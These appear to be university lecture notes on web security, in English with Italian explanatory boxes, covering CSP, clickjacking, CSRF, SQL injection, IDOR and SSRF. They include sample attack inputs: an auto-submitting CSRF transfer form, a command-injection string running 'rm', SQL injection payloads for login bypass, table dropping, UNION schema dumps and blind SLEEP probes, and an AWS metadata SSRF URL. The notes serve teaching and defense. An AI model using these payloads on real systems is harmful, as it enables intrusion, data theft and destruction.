
### Other directives
CSP controls much more than scripts: `style-src`, `img-src`, `font-src`, `object-src`, `frame-src`, `worker-src`, ...

Orthogonally, it protects against two other threats:
- *framing-based attacks* ([[#Clickjacking|clickjacking]]) → `frame-ancestors`
- *insecure loads* → `upgrade-insecure-requests` (rewrites `http://` subresources to `https://`)

Reference: [MDN – CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)

### Clickjacking
**Clickjacking** (_UI redressing_): the attacker's page loads the victim site in an *invisible iframe* (`opacity: 0`) and places it *exactly over* a harmless-looking button ("Play video", "Claim prize"), so the user's click **lands on the victim site**, with the **user's cookies** ("Delete account", "Allow camera", "Like", "Confirm transfer").

SOP does not help: the attacker never *reads* anything, the *user acts*.

Defense: the victim site **forbids being framed** by others:
- `Content-Security-Policy: frame-ancestors 'self'` (or `'none'`)
- legacy equivalent: `X-Frame-Options: DENY`
- *SameSite* cookies also help: a cross-site iframe gets no (`Lax`/`Strict`) session cookie

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```
>  pagina dell'attaccante (visibile)        iframe di bank.com (opacity: 0, sopra)
> ┌──────────────────────────────┐        ┌──────────────────────────────┐
> │  🎁 Hai vinto un iPhone!     │        │  Conferma bonifico a "evil"  │
> │                              │        │                              │
> │     [ RITIRA IL PREMIO ]   ◄─┼─── click ──►  [ CONFERMA ]            │
> └──────────────────────────────┘        └──────────────────────────────┘
> ```
> 
> L'utente vede il bottone del premio, ma il click va al bottone invisibile di `bank.com`, che sta esattamente sopra. La richiesta parte **dall'iframe di bank.com**, con la sessione dell'utente: per la banca è un click legittimo.
> 
> Differenza con il CSRF: qui l'attaccante fa compiere l'azione **all'utente stesso**, quindi i token anti-CSRF **non servono** (il form dentro l'iframe contiene già il token giusto). L'unica difesa è non farsi incorniciare.
> 
> Nota: `frame-ancestors` lo decide il sito **incorniciato** (bank.com), non quello che incornicia.

---
## Cross-Site Request Forgery (CSRF)
### The attack
![[Pasted image 20261220202420.png|532]]

Web clients usually **authenticate with web forms** (cf. [[#Form-based authentication|form-based authentication]]):
1. the client visits the login page
2. the server serves an HTML login form
3. the user submits username/password (`POST`)
4. the server validates, then *creates, stores and returns a cookie*
5. later requests include the cookie; the server *looks it up*

**CSRF** (_Cross-Site Request Forgery_), the big picture: the user logs into `bank.com` and *stays logged in* (session cookie in the browser), then visits a **malicious site**, which *triggers a request* to `bank.com`. The browser **automatically attaches the cookie**, so the request is authenticated and the **forged action** (e.g. a transfer) succeeds.A

![[Pasted image 20261220202441.png|561]]

```html
<form name="transfer" action="http://bank.com/transfer.php">
  <input name="recipient" value="badguy">
  <input name="amount" value="100000">
</form>
<script> document.transfer.submit(); </script>
```

The browser sends the session cookie and the bank fulfills the request: **cookie authentication alone is not sufficient**, and *side effects* (privileged operations) may occur.

Examples: transfer money, change account settings (password, email), *reprogram a home router* (LAN attacks).

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Il CSRF è il "rovescio" dell'XSS:
> - **XSS** → l'attaccante esegue codice **dentro** il sito; il sito si fida di uno script che non è suo
> - **CSRF** → l'attaccante resta **fuori** dal sito; il sito si fida di una richiesta solo perché ha il **cookie giusto**, senza chiedersi **chi** l'ha fatta partire
> 
> La SOP non aiuta perché l'attaccante non deve **leggere** nulla: gli basta che la richiesta **arrivi** (cf. [[#Same-Origin Policy (SOP)|SOP]]). Non vede la risposta della banca, ma il bonifico è già partito.
> 
> Il caso del router è interessante: `http://192.168.1.1/admin` non è raggiungibile da Internet, ma il **browser della vittima** sta nella LAN, quindi una pagina esterna può fargli mandare richieste al router (magari con le credenziali di default).

### CSRF defenses
- **SameSite cookies** → the browser *withholds the cookie* on cross-site requests
- **anti-CSRF tokens** → a *secret per-session token* the attacker cannot guess
- **Origin / Fetch Metadata validation** → check *where the request came from*
- **double-submit cookies** → a *stateless* token check

Modern baseline: explicit `SameSite` on session cookies, plus tokens or Fetch Metadata checks for *state-changing* requests (most frameworks, e.g. Django, Rails, Spring, provide token-based protection by default).

#### SameSite cookies
A cookie attribute that tells the browser **when to attach the cookie** on cross-site requests:
- `SameSite=Strict` → **never** sent on any cross-site request (can break normal navigation)
- `SameSite=Lax` → sent **only on top-level `GET` navigations**, not on cross-site `POST` or subresources
- `SameSite=None` → **always** sent (requires `Secure`; needed for legitimate cross-site use)

> [!warning] The default if the attribute is missing differs between browsers!
> - **Chromium** (Chrome, Edge, Opera) → treated as **`Lax`** since 2020 → our CSRF `POST` is **blocked**
> - **Firefox**, **Safari** → **no `Lax` default** → the cookie is still sent, **the attack works**
> 
> So: **always set `SameSite` explicitly**.

It's not a complete solution: `GET`-based state changes can still be forged under `Lax`, and *"site" is coarser than origin* (a compromised subdomain counts as same-site), so combine it with anti-CSRF tokens for sensitive, state-changing actions.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Quando parte il cookie di `bank.com` se la richiesta nasce da `evil.com`?
> 
> |Request from `evil.com`|`Strict`|`Lax`|`None`|
> |---|---|---|---|
> |click on a link `<a href="https://bank.com/...">`|✗|✓|✓|
> |auto-submitted `<form method="POST">`|✗|✗|✓|
> |`<img src="https://bank.com/...">`|✗|✗|✓|
> |`<iframe src="https://bank.com/...">`|✗|✗|✓|
> 
> Perché `Strict` "rompe la navigazione": se arrivi su `bank.com` cliccando un link da una mail, il cookie non viene mandato e ti ritrovi **sloggato**, anche se eri loggato.
> 
> Perché `Lax` non basta da solo: se la banca accetta `GET /transfer?to=evil&amount=1000` (cosa che non dovrebbe mai fare, i `GET` non dovrebbero cambiare stato), basta un link o un redirect top-level per farlo partire **con** il cookie.
> 
> "Same-**site**" vuol dire stesso dominio registrabile (es. `example.com`): `blog.example.com` e `bank.example.com` sono **same-site** anche se sono **cross-origin**. Quindi un sottodominio compromesso supera `SameSite`.

#### Anti-CSRF tokens
The server embeds a **random per-user token** in every *security-sensitive, state-changing* form (e.g. `<input type=hidden value=23a3af01b>`), and *accepts the request only if the token is valid*.

How **not** to generate them:
- *hash of the user ID* → forgeable (anyone can compute it)
- *the session ID itself* → leaking the URL leaks the session
- the token must be **unpredictable** to an attacker

**Bind the token to the session**, with a *server-side state table* mapping session to token (e.g. CSRFGuard), or a *keyed HMAC of the session ID* (no extra state; e.g. Ruby on Rails).

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Perché il token ferma l'attaccante? Il form forgiato su `evil.com` deve contenere il token giusto, ma il token sta **dentro la pagina** di `bank.com`. Per leggerlo, `evil.com` dovrebbe leggere una risposta cross-origin, e questo la **SOP lo blocca**.
> 
> Quindi le due cose lavorano insieme: la SOP impedisce di **leggere**, il token trasforma un'azione che richiedeva solo di **inviare** in una che richiede anche di **leggere**.
> 
> Con l'HMAC il server non deve ricordarsi nulla:
> 
> ```
> token = HMAC(K_server, session_id)
> ```
> 
> Alla richiesta ricalcola l'HMAC dal cookie di sessione e lo confronta col token del form. Senza $K_{server}$ l'attaccante non può calcolarlo (cf. MAC in [[Symmetric Cryptography]]).
> 
> Nota: se il sito ha un'**XSS**, il token non serve più: lo script iniettato gira nell'origin del sito, legge il token dalla pagina e manda la richiesta. L'XSS batte (quasi) tutte le difese CSRF.

#### Checking where a request came from
How can we acknowledge from which website a request came from? To know it, the server have three different headers that the browser attach to the request by itself.

- `Referer` → the URL of the previous page; often *suppressed* (`Referrer-Policy`, proxies, privacy settings), and apps can't afford to block those users, so it's **unreliable** as the only check
- `Origin` → only the origin, sent on *cross-origin* and *state-changing* requests; *harder to suppress*
- **Fetch Metadata** (all major browsers) → the browser *labels every request* with `Sec-Fetch-Site: same-origin | same-site | cross-site | none`; it's **set by the browser**, so page scripts **cannot forge it**, and the server policy is to *reject cross-site requests* to state-changing endpoints

Simple to deploy as *one central check* (middleware), no per-form changes.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Un middleware con Fetch Metadata:
> 
> ```python
> def csrf_check(request):
>     site = request.headers.get("Sec-Fetch-Site")
>     if site is None:                       # browser vecchio o client non-browser
>         return allow()
>     if site in ("same-origin", "none"):    # "none" = l'utente ha digitato l'URL / bookmark
>         return allow()
>     if request.method == "GET" and request.headers.get("Sec-Fetch-Mode") == "navigate":
>         return allow()                     # navigazione normale da link esterno
>     return reject()                        # cross-site POST, img, fetch, ... → bloccato
> ```
> 
> Il vantaggio rispetto ai token: un'unica funzione davanti a tutta l'app, invece di dover aggiungere il token in ogni form.

#### Double-submit cookies
The server hands out a *session cookie* and an *anti-CSRF cookie*:
- the anti-CSRF cookie holds a **secret nonce**, unreadable to the attacker (SOP)
- *JavaScript copies* the cookie's nonce into each form (a hidden field)
- the client sends **both** the cookie and the form field; the server **checks they match**

Advantage: *no server-side state* (just compare the two values). Disadvantage: **cookie tossing** (if the attacker controls a *subdomain*, they may *set the cookie value*, cf. [[#Cookie attributes for security|cookie scope]]).

Fixes: *signed double-submit* (token = HMAC bound to the session) and the `__Host-` cookie prefix.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
**Il problema che risolve.** Con i normali token anti-CSRF il server deve salvare da qualche parte quale token ha dato a quale sessione, per poi controllarlo. Il double-submit evita questa tabella.
>
>**Come funziona, passo per passo:**
>
>1. Al login il server manda al browser **due cookie**: quello di sessione e un cookie anti-CSRF che contiene un valore casuale:
>    
>    ```http
>    Set-Cookie: session=abc123
>    Set-Cookie: csrf=X7f9Q2
>    ```
>    
>2. Quando la pagina ha un form, uno script del sito **legge** il cookie `csrf` e copia il suo valore in un campo nascosto del form:
>    
>    ```html
>    <input type="hidden" name="csrf" value="X7f9Q2">
>    ```
>    
>1. All'invio del form il browser manda il valore **due volte** (da qui il nome _double-submit_): una nel cookie, allegato in automatico, e una nel campo del form.
>    
>    ```http
>    POST /transfer
>    Cookie: session=abc123; csrf=X7f9Q2
>    
>    recipient=lea&amount=50&csrf=X7f9Q2
>    ```
>    
>2. Il server controlla solo che **i due valori coincidano**. Non deve sapere quale fosse il valore giusto: gli basta che siano uguali.
>
>**Perché blocca il CSRF.** L'attaccante su `evil.com` può far mandare la richiesta a `bank.com`, e il browser allegherà il cookie `csrf=X7f9Q2`. Ma per mettere lo **stesso valore** nel campo del form dovrebbe conoscerlo, cioè leggere un cookie di `bank.com`, e la **SOP glielo impedisce**. Quindi il suo form conterrà un valore inventato, i due valori non coincidono e il server rifiuta.
>
>**Lo svantaggio: il cookie tossing.** L'attaccante non riesce a **leggere** il cookie, ma in certi casi può **scriverlo**. Come avevamo visto con i cookie, un sottodominio può impostare cookie per il dominio padre. Se l'attaccante controlla `evil.bank.com` (o un sottodominio vulnerabile):
>
>3. da lì imposta un cookie scelto da lui: `Set-Cookie: csrf=AAAA; Domain=bank.com`;
>4. poi forgia il form con il campo `csrf=AAAA`;
>5. al server arrivano cookie `AAAA` e campo `AAAA`: coincidono, e la richiesta viene accettata.
> 
> Le due fix chiudono il buco da due lati:
> - con `__Host-csrf` il browser rifiuta cookie con `Domain`, quindi il sottodominio non può impostarlo
> - con la versione **firmata** il valore deve essere `HMAC(K, session_id)`, e l'attaccante non sa calcolarlo anche se può scrivere il cookie

---
## SQL injection
### Server side of web applications
![[Pasted image 20261224153836.png]]

The server side is a **program run by the web server on each HTTP request** (in interpreters, application servers or frameworks) that implements the application's *logic tier*.

It produces *dynamic HTML* or *structured data* (JSON), and it is **stateful**: it uses *permanent storage* (files, databases).

### Command injection
The general problem: server code that **builds a command from user input**, then **evaluates it**:

```php
$v = $_GET['number'];
echo "square of $v is: ";
eval('echo ' . $v . ' * ' . $v . ';');   // calc.php
```

- good user: `calc.php?number=5`
- bad user: `calc.php?number=5; system('rm *.*');` → the evaluated string now *runs an attacker command*

Root cause: attacker-controlled **data** is **interpreted as code**. **SQL injection** is the special case where the "command" is a *SQL query*.

### The classic SQLi

> [!info] SQL: a quick reminder
> SQL is the most widely used database query language (mostly vendor-independent):
> - *read* → `SELECT * FROM person WHERE username='Lea';`
> - *insert* → `INSERT INTO person (Username, PW) VALUES ('Alex', '12345');`
> - *modify* → `UPDATE person SET PW='cut3_Cat' WHERE username='Alex';`
> 
> The query is a **string the application assembles**, often from user input.

The classic **vulnerable pattern**:
```php
$user = $_GET['user'];
$sql  = "SELECT passwd FROM users WHERE username='$user'";
$rs   = $db->executeQuery($sql);
```

Enter `user = '; DROP TABLE users; --`: the `--` *comments out* the trailing quote, and the query becomes **two statements**; the second *drops the table*.

It's another instance of *input-validation vulnerability* (CWE-89); cf. xkcd 327 "Exploits of a Mom" (little Bobby Tables).

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Seguiamo la stringa che arriva al database:
> 
> ```sql
> -- template
> SELECT passwd FROM users WHERE username='$user'
> 
> -- user = Lea
> SELECT passwd FROM users WHERE username='Lea'
> 
> -- user = '; DROP TABLE users; --
> SELECT passwd FROM users WHERE username=''; DROP TABLE users; --'
> --                                       └┘ chiude la stringa
> --                                         └───────────────┘ nuovo statement
> --                                                          └──┘ commenta l'apice finale
> ```
> 
> L'apice `'` è il carattere che fa "uscire" l'input dalla stringa ed entrare nella **sintassi** della query. Da quel momento l'attaccante scrive SQL, non dati.
> 
> È lo stesso schema di tutta la parte injection: XSS (dati → HTML/JS nel browser), command injection (dati → shell/`eval`), SQLi (dati → SQL nel DB), e anche il buffer overflow (dati → indirizzo di ritorno). In tutti i casi manca il confine tra **dati** e **codice**.
> 
> Nota: lo stacked query con `;` funziona solo se il driver accetta più statement in una chiamata (molti non lo fanno), ma le varianti sotto funzionano anche con uno statement solo.

### What attackers achieve
- **bypass authentication / read others' data** → `... AND order_month=0 OR 1=1` makes the `WHERE` clause *always true*; `' OR pwd LIKE '%` as username and password *logs in as the first user* (often the admin)
- **modify data** → create users, reset passwords (`'; UPDATE users SET email=...; --`)
- **read other tables** via `UNION` → `' AND 1=0 UNION SELECT table_schema, table_name FROM information_schema.tables --` dumps the *database schema* alongside an empty first result

> [!example] MOVEit Transfer (2023)
> - a file-transfer product with an **unauthenticated SQLi** (CVE-2023-34362)
> - **mass-exploited** by the **Cl0p** gang for **data-theft extortion** (cf. [[Malware#Ransomware|double extortion]])
> - about **2,100 organizations** and **60+ million individuals** affected
> 
> SQLi is from the '90s, and it's still current.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> Login bypass:
> 
> ```sql
> SELECT * FROM users WHERE user='$u' AND pwd='$p'
> 
> -- u = ' OR '1'='1' --
> SELECT * FROM users WHERE user='' OR '1'='1' --' AND pwd='...'
> ```
> 
> Il `WHERE` è sempre vero e il controllo sulla password è commentato: la query restituisce **tutte** le righe, e il codice tipicamente prende la prima, che spesso è l'admin (creato per primo).
> 
> Il trucco del `UNION`: l'app mostra a schermo il risultato di una query su una tabella "innocua" (es. prodotti). Con `UNION` si **attacca** un secondo `SELECT` su qualsiasi altra tabella, e i risultati compaiono **nella pagina** al posto dei prodotti:
> - `AND 1=0` svuota il primo risultato, così si vede solo quello dell'attaccante
> - il secondo `SELECT` deve avere lo **stesso numero di colonne** del primo (si trova per tentativi)
> - `information_schema.tables` è il "catalogo" del DB: prima si leggono i nomi delle tabelle, poi si va a prendere `users`

### Blind SQL injection
The vulnerable app returns **no DB output**, only a *binary signal* (yes/no, error/no error, HTTP 2xx/5xx).

The attacker uses a **side channel** to extract data *one bit at a time*:
- *content-based* → use the binary answer to guess (e.g. "is the first char of the password > `'m'`?")
- *time-based* → make the query *slow on true* (e.g. `SLEEP`), and measure the response time

Slow, but *fully automatable* (sqlmap).

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> La pagina risponde solo "utente esiste" / "utente non esiste". L'attaccante fa domande sì/no:
> 
> ```sql
> ' AND SUBSTRING((SELECT pwd FROM users WHERE user='admin'),1,1) > 'm' --   → esiste?  sì
> ' AND SUBSTRING((SELECT pwd FROM users WHERE user='admin'),1,1) > 's' --   → esiste?  no
> ...
> ```
> 
> È una **ricerca binaria**: con ~7 domande trova un carattere ASCII, poi passa al secondo, ecc. Lento a mano, banale per un tool.
> 
> Se la pagina è identica in tutti i casi, si usa il **tempo**:
> 
> ```sql
> ' AND IF(SUBSTRING(pwd,1,1)='a', SLEEP(5), 0) --
> ```
> 
> Risposta dopo 5 secondi = vero. È lo stesso concetto dei side channel visti in crittografia: l'informazione esce da un canale che non doveva trasportarla.

### Preventing SQLi
**Input validation is not enough**:
- **filtering special characters** (negative filtering) is typically *incomplete*: easy to forget a character, and it can reject valid input (e.g. `"O'Brien"`)
- **allow-listing** (positive filtering) is better, but *restrictive*: check the *data type* (e.g. must be an integer), allow only a *well-defined safe set* (regex)
- **client-side validation does not help at all**: the attacker can `POST` any value, regardless of the HTML form or disabled JavaScript

The real fix *separates code from data*, so input can **never change the query structure**.

#### Prepared statements
Most injection attacks work because *data are interpreted as code*:
- **bind variables** → placeholders *guaranteed to be data, never code*
- **prepared statements** → the query structure is *fixed and parsed before* the data is bound

```java
PreparedStatement ps = db.prepareStatement(
    "SELECT pizza, toppings, quantity, order_day " +
    "FROM orders WHERE userid=? AND order_month=?");
ps.setInt(1, session.getCurrentUserId());
ps.setInt(2, Integer.parseInt(request.getParameter("month")));
ResultSet res = ps.executeQuery();
```

The query is *parsed without the data* and bind variables are *typed*, so injected SQL can **no longer change the query's structure**. Every language has this; ORMs and query builders use it by default, and SQLi returns at their *escape hatches* (raw queries built by string concatenation).

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> La differenza è **quando** il DB fa il parsing:
> 
> ```
> concatenazione:   "...WHERE user='" + input + "'"  →  parse(query + dati insieme)
>                                                        l'input può cambiare l'albero sintattico
> 
> prepared:         parse("...WHERE user=?")          →  albero già fisso
>                   bind(1, input)                    →  input = valore di una foglia, sempre
> ```
> 
> Con il prepared statement, l'input `' OR '1'='1` viene cercato **letteralmente** come nome utente (cerca un utente che si chiama proprio `' OR '1'='1`), non trova niente, fine.
> 
> Ed è per questo che è la fix "vera": non bisogna prevedere tutti i caratteri pericolosi, perché per costruzione non esiste un input che possa diventare codice. È l'equivalente SQL di "safe framework con auto-escaping" per l'XSS.
> 
> Attenzione: i placeholder valgono solo per i **valori**, non per i nomi di tabelle/colonne o per `ORDER BY`. Lì serve un'allow-list (es. `if col in ("name", "date")`).

---
## Server-side flaws beyond injection
### Broken access control (IDOR)
OWASP's top category (A01): the server **does not check whether this user may access this object**.

**IDOR** (_Insecure Direct Object Reference_): `GET /api/invoices/1041` returns *my* invoice; what about `/api/invoices/1042`? *Authentication* (who are you?) is fine; *authorization* (may you?) is **missing**.

> [!example] First American Financial (2019)
> About **885 million mortgage documents** reachable by **changing the document number** in a URL.

No injection, no memory corruption: the request is *perfectly well-formed*.

Defense: **check ownership on every request**, *server-side*, *deny by default* (random IDs only hide the problem, they are not an access check). Access control models in depth: L21.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```python
> # vulnerabile: controlla solo che tu sia loggato
> @login_required
> def get_invoice(request, invoice_id):
>     return Invoice.objects.get(id=invoice_id)
> 
> # corretto: controlla che la fattura sia tua
> @login_required
> def get_invoice(request, invoice_id):
>     return Invoice.objects.get(id=invoice_id, owner=request.user)   # altrimenti 404
> ```
> 
> È il bug più "stupido" e il più diffuso: nessun tool di fuzzing o sanitizer lo trova, perché il programma fa esattamente quello che è scritto, non crasha e non c'è niente di malformato (cf. [[Finding Bugs]]). Manca proprio la **regola**.
> 
> Perché gli ID random (UUID) non bastano: rendono difficile **indovinare** gli ID, ma gli ID finiscono comunque in URL condivisi, log, email, cronologia del browser. Chi ne ottiene uno può accedere, perché il server continua a non controllare chi lo chiede.

### Server-Side Request Forgery (SSRF)
Feature: the server **fetches a URL for the user** (link previews, image import, webhooks, PDF rendering).

Attack: give it an **internal URL**; the request comes *from inside the network*, so firewall rules and *IP-based trust* no longer apply. Targets: internal admin panels, databases, and the *cloud metadata service*.

Example target: `http://169.254.169.254/latest/meta-data/` (on AWS IMDSv1 this returns *temporary credentials* of the server's cloud role).

> [!example] Capital One (2019)
> - **SSRF** via a misconfigured firewall, then **stolen cloud credentials**
> - data of about **100 million customers** in the US and Canada

Defenses:
- *allow-list destinations*
- *block internal ranges* (also after redirects/DNS resolution)
- require **IMDSv2** (session token)

Now part of OWASP A01:2025 (Broken Access Control).

>[!tldr]
>Si fa fare una richiesta ad un URL interno (privato) e il server, inconsciamente, mostra l’anteprima all’attaccante.

> [!info] Capiamo
> ![[bangdesk.gif]]
> 
> ```
>  attaccante ──"anteprima di http://169.254.169.254/..."──► [ web server ] ──► metadata service
>                                                                │                  │
>  attaccante ◄────────────── credenziali AWS ◄──────────────────┘◄─────────────────┘
>      (da fuori non può raggiungere 169.254.169.254, ma il server sì)
> ```
> 
> È il **confused deputy**: il server ha privilegi di rete che l'attaccante non ha, e l'attaccante gli fa usare quei privilegi per conto suo. Lo stesso schema del CSRF, ma lato server (lì il "deputy" era il browser con i cookie).
> 
> Perché bisogna controllare **dopo** redirect e DNS: se controllo solo la stringa dell'URL, l'attaccante passa `https://evil.com/img.png`, che sembra innocuo ma
> - risponde con un **redirect** `302 → http://169.254.169.254/...`, oppure
> - il dominio `evil.com` **risolve** a `127.0.0.1` o a un IP interno (e magari cambia IP tra il controllo e la richiesta: _DNS rebinding_)
> 
> Quindi si controlla l'**IP effettivo** a cui ci si connette, a ogni hop.
> 
> Perché **IMDSv2** aiuta: per avere le credenziali serve prima una richiesta `PUT` con un header speciale che restituisce un token, e poi il token in un header della `GET`. Una SSRF tipica controlla solo l'URL di una `GET`, non metodo e header, quindi non riesce a fare questo scambio.

---
## Web security 2, in a glimpse

|Concept|Key idea|Main pitfall|
|---|---|---|
|CSP|browser loads only **allowed** scripts|mitigates XSS, doesn't stop it; host allow-lists are bypassable|
|Clickjacking|invisible iframe steals the user's **click**|SOP and CSRF tokens don't help|
|CSRF|forged request rides the victim's **cookies**|cookie auth alone is insufficient|
|SQLi|input changes the **query structure**|filtering is incomplete|
|IDOR|valid request for **someone else's** object|authentication ≠ authorization|
|SSRF|server fetches an **internal** URL for you|IP-based trust, cloud metadata|

|Attack|Defense|
|---|---|
|XSS (defense in depth)|**strict CSP** (nonce/hash + `strict-dynamic`), **Trusted Types**|
|Malicious third-party JS|**SRI**, self-hosting|
|Clickjacking|`frame-ancestors` / `X-Frame-Options`, SameSite|
|CSRF|explicit **SameSite** + **anti-CSRF tokens** or **Fetch Metadata** checks; signed double-submit + `__Host-`|
|SQLi|**prepared statements** (parameterized queries); allow-list where placeholders can't be used|
|IDOR|ownership check on **every** request, server-side, deny by default|
|SSRF|allow-list destinations, block internal ranges after redirects/DNS, **IMDSv2**|

Take-home messages:
- *CSP* mitigates XSS by restricting scripts; it is defense in depth, not a cure
    - modern baseline: strict CSP (nonce or hash + `strict-dynamic`), Trusted Types for DOM sinks
    - pin third-party scripts with SRI; forbid framing with `frame-ancestors`
- *CSRF* abuses the browser's automatic cookie attachment; cookie auth alone is insufficient
    - defenses: explicit `SameSite` (defaults differ by browser), anti-CSRF tokens, Origin/Fetch Metadata checks
- *SQL injection* is data interpreted as code; validation helps but is incomplete
    - the real fix is prepared statements (parameterized queries), which separate code from data
- XSS and SQLi: never mix untrusted input into a trusted interpreter
- IDOR and SSRF: the server must check who may access what, and where it sends requests